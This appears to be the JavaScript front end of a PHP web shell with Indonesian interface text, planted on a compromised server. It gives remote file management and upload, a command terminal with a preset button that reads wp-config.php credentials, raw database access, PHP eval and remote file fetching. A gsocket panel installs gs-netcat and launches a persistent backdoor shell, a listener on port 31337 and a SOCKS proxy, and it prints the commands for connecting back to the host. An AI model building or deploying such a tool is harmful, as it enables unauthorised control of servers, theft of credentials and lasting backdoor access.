const $=id=>document.getElementById(id);
async function api(a,params={},method='GET'){
  const fd=new URLSearchParams(Object.entries({a,k:K,...(params||{})}).map(([x,y])=>[x,y]));
  const r=await fetch(location.pathname+'?'+fd.toString(),{method});
  const j=await r.json();
  if(j.ok===false) throw new Error(j.msg||'err');
  return j;
}
async function post(a,params={}){
  const fd=new FormData(); fd.append('a',a); fd.append('k',K);
  for(const [x,y] of Object.entries(params)) fd.append(x,typeof y==='object'?JSON.stringify(y):y);
  const r=await fetch(location.pathname,{method:'POST',body:fd});
  const j=await r.json();
  if(j.ok===false) throw new Error(j.msg||'err');
  return j;
}
/* tabs */
$('tabs').addEventListener('click',e=>{
  const b=e.target.closest('button'); if(!b)return;
  document.querySelectorAll('nav.tabs button').forEach(x=>x.classList.toggle('on',x===b));
  document.querySelectorAll('.panel').forEach(p=>p.classList.toggle('on',p.id==='p-'+b.dataset.t));
  if(b.dataset.t==='db') loadTables();
  if(b.dataset.t==='gs') gStatus();
  if(b.dataset.t==='tools'){ loadProcs(); loadNet(); }
});

/* ---------------- sys ---------------- */
async function loadEng(){
  const j=await api('engines'); ENG=j.used||'(emulated)'; $('englbl').textContent='engine: '+ENG;
  const en=j.engines; let h='<table class="kv"><tr><td>executor aktif</td><td class="ok">'+(ENG||'<b>EMULATED</b>')+'</td></tr>';
  for(const k in en){ if(k==='disabled')continue;
    h+='<tr><td>'+k+'()</td><td>'+(en[k]?'<span class="ok">✓</span>':'<span class="bad">✕ disable</span>')+'</td></tr>'; }
  h+='<tr><td>disable_functions</td><td class="mut">'+((en.disabled||[]).join(', ')||'(kosong)')+'</td></tr>';
  h+='<tr><td>mem / upload_max / post_max</td><td>'+j.mem+' / '+j.maxup+' / '+j.post+'</td></tr>';
  h+='<tr><td>open_basedir</td><td class="mut">'+h2(j.ow)+'</td></tr></table>';
  $('eng').innerHTML=h;
}
function h2(s){s=String(s??'');return s.replace(/[<>&]/g,c=>({'<':'&lt;','>':'&gt;','&':'&amp;'}[c]));}
async function loadSys(){
  const j=await api('sysinfo');
  let h=''; for(const k in j) h+='<tr><td>'+h2(k)+'</td><td>'+h2(j[k])+'</td></tr>';
  $('syskv').innerHTML=h;
  const qs=[['id','id'],['uname -a','uname -a'],['df -h','df -h'],['ls -la','ls -la'],['crontab -l','crontab -l'],['ps aux|head','ps aux | head']];
  $('quick').innerHTML=qs.map(q=>'<button class="b" onclick="qcmd(\''+q[1]+'\')">'+q[0]+'</button>').join('');
}
async function qcmd(c){ await termRun(c); tab('term'); }
function tab(t){ document.querySelector('[data-t="'+t+'"]').click(); }

/* ---------------- files ---------------- */
let CURDIR='<?= h($BASE) ?>';
function gotoPath(p){ CURDIR=p; listDir(); }
async function listDir(){
  const j=await api('ls',{p:CURDIR});
  CURDIR=j.p;
  $('pathinp').value=j.p;
  /* breadcrumb */
  const parts=j.p.split('/').filter(Boolean); let acc=''; let cb='<span onclick="gotoPath(\'/\')">/</span> ';
  parts.forEach(p=>{acc+='/'+p; cb+='<span onclick="gotoPath(\''+acc.replace(/'/g,"\\'")+'\')">'+h2(p)+'</span> › ';});
  $('crumb').innerHTML=cb+'<span class="mut">'+h2(j.rel)+'</span>';
  const tb=document.querySelector('#lst tbody'); let h='';
  if(j.parent!==j.p) h+='<tr><td colspan="5"><a href="#" onclick="gotoPath(\''+j.parent.replace(/'/g,"\\'")+'\');return false">⬆ ..</a></td></tr>';
  j.items.forEach(it=>{
    const q=j.p+'/'+it.n;
    const ic=it.d?'📁':(matchExt(it.n)?'📄':'📦');
    h+='<tr><td>'+ic+' <a href="#" onclick="openItem(\''+q.replace(/'/g,"\\'")+'\','+it.d+');return false">'+h2(it.n)+(it.l?'@':'')+'</a></td>'
      +'<td class="size-s">'+(it.d?'dir':fmtS(it.s))+'</td><td class="mut">'+h2(it.mo||'')+'</td><td class="mut">'+h2(it.o||'')+'</td>'
      +'<td class="small">'
      +(it.w?'':'<span class="bad" title="read-only">ro</span> ')
      +'<a href="#" onclick="chmodIt(\''+q.replace(/'/g,"\\'")+'\');return false">chmod</a> · '
      +'<a href="#" onclick="renIt(\''+q.replace(/'/g,"\\'")+'\');return false">ren</a> · '
      +'<a href="#" onclick="cpIt(\''+q.replace(/'/g,"\\'")+'\');return false">copy</a> · '
      +'<a href="#" onclick="delIt(\''+q.replace(/'/g,"\\'")+'\','+it.d+');return false">del</a> · '
      +'<a href="#" onclick="dlIt(\''+q.replace(/'/g,"\\'")+'\');return false">dl</a>'
      +(it.d?' · <a href="#" onclick="zipIt(\''+q.replace(/'/g,"\\'")+'\');return false">zip</a>':'')
      +'</td></tr>';
  });
  tb.innerHTML=h||'<tr><td colspan="5" class="mut">kosong</td></tr>';
}
function matchExt(n){return /\.(php|txt|md|json|xml|html?|css|js|sh|ini|yml|yaml|log|tpl|conf|csv|sql|po|twig)$/i.test(n);}
function fmtS(n){const u=['B','K','M','G'];let i=0;n=+n||0;while(n>=1024&&i<3){n/=1024;i++;}return (i?n.toFixed(1):n)+' '+u[i];}
function openItem(q,isdir){
  if(isdir){gotoPath(q);return;}
  api('read',{p:q}).then(j=>{
    $('editcard').style.display='block'; $('editname').textContent=q+' ('+fmtS(j.size)+', '+j.mode+', '+j.own+')';
    $('editdata').value=j.bin?('«binary» — pakai Download / B64-paste'):j.data;
    $('editdata').readOnly=!!j.bin; hideMsg(); window.scrollTo(0,document.body.scrollHeight);
  }).catch(e=>alert(e.message));
}
function saveEdit(){
  api('save',{p:$('editname').textContent.split(' (')[0],data:$('editdata').value},'GET').then(j=>{$('editmsg').innerHTML='<span class="ok">✓ tersimpan '+fmtS(j.size)+'</span>';listDir();})
   .catch(e=>{$('editmsg').innerHTML='<span class="bad">'+h2(e.message)+'</span>';});
}
function dlIt(q){location.href=location.pathname+'?k='+K+'&a=read&p='+encodeURIComponent(q);}
function hideEdit(){$('editcard').style.display='none';}
function hideMsg(){$('editmsg').innerHTML='';}
async function delIt(q,d){
  if(!confirm('hapus '+(d?'folder(rekursif) ':'')+q+'?'))return;
  try{await post('del',{p:q,rec:d?1:0});listDir();}catch(e){alert(e.message);}
}
async function renIt(q){
  const to=prompt('rename ke:',q.split('/').pop()); if(!to)return;
  try{await post('rename',{from:q,to:q.slice(0,q.lastIndexOf('/'))+'/'+to});listDir();}catch(e){alert(e.message);}
}
async function cpIt(q){
  const to=prompt('copy ke path tujuan:',q); if(!to)return;
  try{const j=await api('read',{p:q});await post('write',{p:to,b64:btoa(unescape(encodeURIComponent(j.data||'')))});listDir();}
  catch(e){ try{await post('fetch',{url:'file://'+q,p:to});listDir();}catch(e2){alert(e2.message);} }
}
async function chmodIt(q){
  const m=prompt('chmod oktet (mis 755/644):','644'); if(!m)return;
  try{await post('chmod',{p:q,m:m});listDir();}catch(e){alert(e.message);}
}
async function mkdirHere(){
  const n=prompt('nama folder baru:','new-folder'); if(!n)return;
  try{await post('mkdir',{p:CURDIR+'/'+n});listDir();}catch(e){alert(e.message);}
}
async function mkfileHere(){
  const n=prompt('nama file baru:','new-file.txt'); if(!n)return;
  try{await post('mkfile',{p:CURDIR+'/'+n,data:''});openItem(CURDIR+'/'+n,false);}catch(e){alert(e.message);}
}
async function zipHere(){
  try{const j=await post('zip',{p:CURDIR});alert('zip ok: '+j.z+' ('+j.files+' file, '+fmtS(j.size)+')');listDir();}catch(e){alert(e.message);}
}
function zipIt(q){post('zip',{p:q}).then(j=>{alert('zip: '+j.z+' ('+j.files+')');}).catch(e=>alert(e.message));}
async function pasteB64(){
  const nm=prompt('nama file tujuan:','shell.php'); if(!nm)return;
  const txt=prompt('tempel base64 (atau isi polos):'); if(txt===null)return;
  try{await post('write',{p:CURDIR+'/'+nm,b64:txt.trim()});listDir();}catch(e){alert(e.message);}
}
function fetchRemote(){
  const u=prompt('URL yang mau di-fetch:','https://example.com/file.zip'); if(!u)return;
  const nm=prompt('simpan sebagai:',u.split('/').pop()||'fetched'); if(!nm)return;
  post('fetch',{url:u,p:CURDIR+'/'+nm}).then(()=>{listDir();}).catch(e=>alert(e.message));
}
function searchHere(){ $('sgdir').value=CURDIR; tab('tools'); $('sgre').focus(); }
function upFiles(files){
  if(!files.length)return;
  const fd=new FormData(); fd.append('a','upload'); fd.append('k',K); fd.append('p',CURDIR);
  [...files].forEach(f=>fd.append('f[]',f));
  fetch(location.pathname,{method:'POST',body:fd}).then(r=>r.json()).then(j=>{
    if(j.ok===false) alert(j.msg);
    listDir();
  });
}
/* drag drop */
const dz=$('drop');
['dragenter','dragover'].forEach(ev=>dz.addEventListener(ev,e=>{e.preventDefault();dz.classList.add('hot');}));
['dragleave','drop'].forEach(ev=>dz.addEventListener(ev,e=>{e.preventDefault();dz.classList.remove('hot');}));
dz.addEventListener('drop',e=>{ upFiles(e.dataTransfer.files); });
dz.addEventListener('click',()=>$('zf').click());

/* ---------------- terminal ---------------- */
async function termRun(cmd){
  if(!cmd.trim())return;
  const out=$('tout');
  out.textContent+='$ '+cmd+'\n';
  try{
    const j=await post('term',{cmd:cmd,cwd:CWDCUR||'<?= h($BASE) ?>'});
    out.textContent+=String(j.out??'')+'\n';
    $('englbl').textContent='engine: '+(j.eng||'?');
    if(/^cd\s/.test(cmd.trim())){ /* follow cd */ const m=/^cd\s*(\S*)/.exec(cmd.trim());
      try{const p=await api('term',{cmd:'pwd',cwd:CWDCUR||'<?= h($BASE) ?>'});CWDCUR=String(p.out||'').trim();}catch(e){}
    }
    $('cwdlbl').textContent=CWDCUR?(' · cwd '+CWDCUR):'';
    if(out.textContent.length>40000) out.textContent=out.textContent.slice(-30000);
    out.scrollTop=out.scrollHeight;
  }catch(e){ out.textContent+='!! '+e.message+'\n'; }
}
function runCmd(){
  const c=$('cmd').value; $('cmd').value='';
  if(c.trim()){HIST.push(c);HI=HIST.length;}
  termRun(c);
}
$('cmd').addEventListener('keydown',e=>{
  if(e.key==='Enter'){runCmd();}
  else if(e.key==='ArrowUp'){e.preventDefault();if(HI>0)$('cmd').value=HIST[--HI]||'';}
  else if(e.key==='ArrowDown'){e.preventDefault();if(HI<HIST.length-1)$('cmd').value=HIST[++HI]||'';else{HI=HIST.length;$('cmd').value='';}}
});
[['id','id'],['uname -a','uname -a'],['ls -la','ls -la'],['df -h','df -h'],['ps aux|head -15','ps aux | head -15'],['crontab -l','crontab -l'],['last|head','last | head'],['cat wp-config.php|head','cat ../../wp-config.php | head']].forEach(q=>{
  $('tquick').insertAdjacentHTML('beforeend','<button class="b" onclick="termRun(\''+q[1]+'\')">'+q[0]+'</button>');
});
setTimeout(()=>termRun('id; uname -a; pwd'),150);

/* ---------------- db ---------------- */
let DBCFG=null;
async function dbCfg(){
  const j=await api('dbcfg'); DBCFG=j;
  $('dbcfg').textContent=`${j.name||'?'}@${j.host||'?'} as ${j.user||'?'} prefix=${j.prefix||'?'}`;
}
async function loadTables(){
  dbCfg();
  try{
    const j=await api('dbtables');
    $('tblsel').innerHTML=j.tables.map(t=>`<option value="${h2(t.t)}">${h2(t.t)} (${t.rows})</option>`).join('')||'<option>(ga ada tabel / db mati)</option>';
    if(j.tables.length) browseTable();
  }catch(e){ $('tblsel').innerHTML='<option>err: '+h2(e.message)+'</option>'; }
}
async function browseTable(o=0){
  const t=$('tblsel').value; if(!t||t.startsWith('err'))return;
  try{
    const j=await api('dbrows',{t:t,o:o});
    let h='<tr>'+j.cols.map(c=>'<th>'+h2(c)+'</th>').join('')+'</tr>';
    j.rows.forEach(r=>{ h+='<tr>'+j.cols.map(c=>'<td class="small">'+h2(String(r[c]??'').slice(0,120))+'</td>').join('')+'</tr>'; });
    $('dbtbl').innerHTML=h;
    $('tblinfo').textContent=`total ${j.total} baris · nampil ${(j.off||0)+1}-${(j.off||0)+j.rows.length}`;
  }catch(e){ $('dbtbl').innerHTML='<tr><td class="bad">'+h2(e.message)+'</td></tr>'; }
}
async function runSql(){
  try{
    const j=await post('dbsql',{sql:$('sqlbox').value});
    if(j.cols){
      let h='<tr>'+j.cols.map(c=>'<th>'+h2(c)+'</th>').join('')+'</tr>';
      j.rows.forEach(r=>{h+='<tr>'+j.cols.map(c=>'<td class="small">'+h2(String(r[c]??'').slice(0,120))+'</td>').join('')+'</tr>';});
      $('sqlres').innerHTML=h+`<tr><td colspan="${j.cols.length}" class="mut">${j.truncated?'(dipotong 300)':''}</td></tr>`;
      $('sqlmsg').innerHTML='<span class="ok">✓</span>';
    } else {
      $('sqlmsg').innerHTML='<span class="ok">✓ affected='+j.affected+' insert_id='+j.insert+'</span>'; $('sqlres').innerHTML='';
    }
  }catch(e){ $('sqlmsg').innerHTML='<span class="bad">'+h2(e.message)+'</span>'; }
}

/* ---------------- tools ---------------- */
async function loadProcs(){
  const j=await api('procs');
  let h='<tr><th>PID</th><th>State</th><th>RSS</th><th>CMD</th></tr>';
  j.procs.forEach(p=>{h+=`<tr><td>${p.pid}</td><td>${p.state}</td><td class="small">${fmtS(p.rss*1024)}</td><td class="small">${h2(p.cmd)}</td></tr>`;});
  $('proctbl').innerHTML=h;
}
async function loadNet(){
  const j=await api('net');
  let h='<tr><th>Local</th><th>Remote</th><th>State</th></tr>';
  j.conn.forEach(c=>{h+=`<tr><td class="small">${h2(c.la)}</td><td class="small">${h2(c.ra)}</td><td class="${c.st==='LISTEN'?'ok':'mut'}">${c.st}</td></tr>`;});
  $('nettBL').innerHTML=h;
}
async function doSearch(){
  try{
    const j=await api('search',{p:$('sgdir').value,re:$('sgre').value});
    let h=j.hits.map(x=>`<tr><td class="small mut nowrap">${h2(x.f)}:${x.ln}</td><td class="small">${h2(x.t)}</td></tr>`).join('');
    $('sres').innerHTML=`<table>${h||'<tr><td class="mut">nol</td></tr>'}</table>`;
  }catch(e){ $('sres').innerHTML='<span class="bad">'+h2(e.message)+'</span>'; }
}
async function tailLog(){
  try{
    const j=await api('taillog',{p:$('tlp').value,n:$('tln').value});
    $('tlout').textContent=j.lines.join('');
  }catch(e){ $('tlout').textContent='!! '+e.message; }
}
async function doEval(){
  try{
    const j=await post('evalphp',{code:$('evalbox').value});
    $('evalout').textContent=String(j.out||'')+(j.ret!==undefined?('\n=> '+j.ret):'');
  }catch(e){ $('evalout').textContent='!! '+e.message; }
}
async function b64go(m){
  try{ const j=await post('b64tool',{mode:m,data:$('b64in').value}); $('b64out').textContent=String(j.out); }
  catch(e){ $('b64out').textContent='!! '+e.message; }
}

/* ---------------- gsocket ---------------- */
function setSec(s){ $('gssec').textContent=s||'——'; }
$('gssec').addEventListener('click',()=>{
  const t=$('gssec').textContent; if(!t||t==='——')return;
  navigator.clipboard?.writeText(t).then(()=>{ $('gssec').textContent='✓ copied'; setTimeout(gStatus,900); });
});
async function gStatus(){
  try{
    const j=await api('gstatus');
    let h='<tr><td>binary</td><td>'+(j.found?('<span class="ok">✓ '+h2(j.bin)+'</span>'):'<span class="bad">✕ belum ada</span>')+'</td></tr>';
    h+='<tr><td>versi</td><td>'+h2(j.ver||'?')+'</td></tr>';
    h+='<tr><td>proses jalan</td><td>'+(j.procs.length?j.procs.map(p=>'<span class="ok">#'+p.pid+'</span> '+h2(p.cmd)).join('<br>'):'<span class="mut">ga ada</span>')+'</td></tr>';
    h+='<tr><td>secret</td><td>'+(j.secret?('<code style="color:var(--yl)">'+h2(j.secret)+'</code>'):'<span class="mut">belum di-generate</span>')+'</td></tr>';
    $('gst').innerHTML=h;
    setSec(j.secret);
    opsCmds(j.secret);
    if(j.logtail&&j.logtail.length) $('gslogtail').textContent=j.logtail.join('');
  }catch(e){ $('gst').innerHTML='<tr><td class="bad">'+h2(e.message)+'</td></tr>'; }
}
function opsCmds(s){
  s=s&&s!=='——'?s:'<SECRET>';
  $('gsops').textContent=
`# === dari mesin lo, connect ke host ini (dua ujung SECRET sama) ===

# A. PTY shell interaktif multi-client (paling enak):
gs-netcat -s ${s} -i
#   alias:  gsocket -s ${s} bash

# B. port-forward / listener (tombol "Start nc listener" udah nyalain di host):
gs-netcat -s ${s} -p 31337
#   alias:  gsocket -s ${s} nc gsocket 31337

# C. SOCKS proxy lewat host ini: server udah -l -S, client:
gs-netcat -s ${s} -p 1080

# cek proses:  pgrep -af 'gs-netcat|gsocket'   ·   stop: tombol ■ Stop.`;
}
function gsRenderLog(steps){
  $('gslog').innerHTML='<table>'+steps.map(s=>
    `<tr><td class="small mut">${h2(s.step)}</td><td class="small">${h2((s.tail||'').slice(-160))}</td><td class="small ${s.rc===0?'ok':'bad'}">rc=${s.rc??'?'}/${h2(s.eng||'')}</td></tr>`).join('')+'</table>';
}
async function gInstall(){
  $('gslog').innerHTML='<span class="mut">install jalan… (apt → deb-extract → install.sh → static) bisa sampe 1 menit</span>';
  try{
    const j=await post('ginstall');
    gsRenderLog(j.log);
    await gStatus();
    if(j.found) $('gslog').insertAdjacentHTML('beforeend','<div class="ok" style="margin-top:6px">✓ ketemu: '+h2(j.bin)+'</div>');
  }catch(e){ $('gslog').innerHTML='<span class="bad">'+h2(e.message)+'</span>'; }
}
async function gSecret(){
  try{ const j=await post('gsecret'); setSec(j.secret); opsCmds(j.secret); await gStatus(); }
  catch(e){ alert(e.message); }
}
async function gStart(mode){
  try{
    const j=await post('gstart',{mode:mode,port:31337});
    $('gslog').innerHTML='<div class="ok">started pid='+h2(String(j.pid||j.pids||'?'))+' mode='+j.mode+(j.alive?' <span class="ok">(hidup)</span>':' <span class="bad">(cek log — mungkin exits cepet)</span>')+'</div><div class="small mut" style="margin-top:4px">cmd: '+h2(String(j.cmd||''))+'</div>';
    setSec(j.secret); opsCmds(j.secret);
    if(j.logtail&&j.logtail.length)$('gslogtail').textContent=j.logtail.join('');
    setTimeout(gStatus,2500);
  }catch(e){ $('gslog').innerHTML='<span class="bad">'+h2(e.message)+'</span>'; }
}
async function gStop(){
  try{ const j=await post('gstop'); $('gslog').innerHTML='<div>killed: '+h2((j.killed||[]).join(','))+'</div>'; setTimeout(gStatus,1500);}catch(e){alert(e.message);}
}

/* boot */
loadEng(); loadSys(); listDir();
(async()=>{ try{const j=await api('gstatus'); $('gsum').innerHTML=
  (j.found?('✓ gsocket ada ('+h2(j.bin)+') — secret: '+(j.secret?h2(j.secret):'belum') ):'○ gsocket belum terpasang — buka tab GSocket')
  +(j.procs.length?(' · '+j.procs.length+' proses jalan'):'');
}catch(e){$('gsum').textContent='gsocket status err';} })();
</script>
</body>
</html>
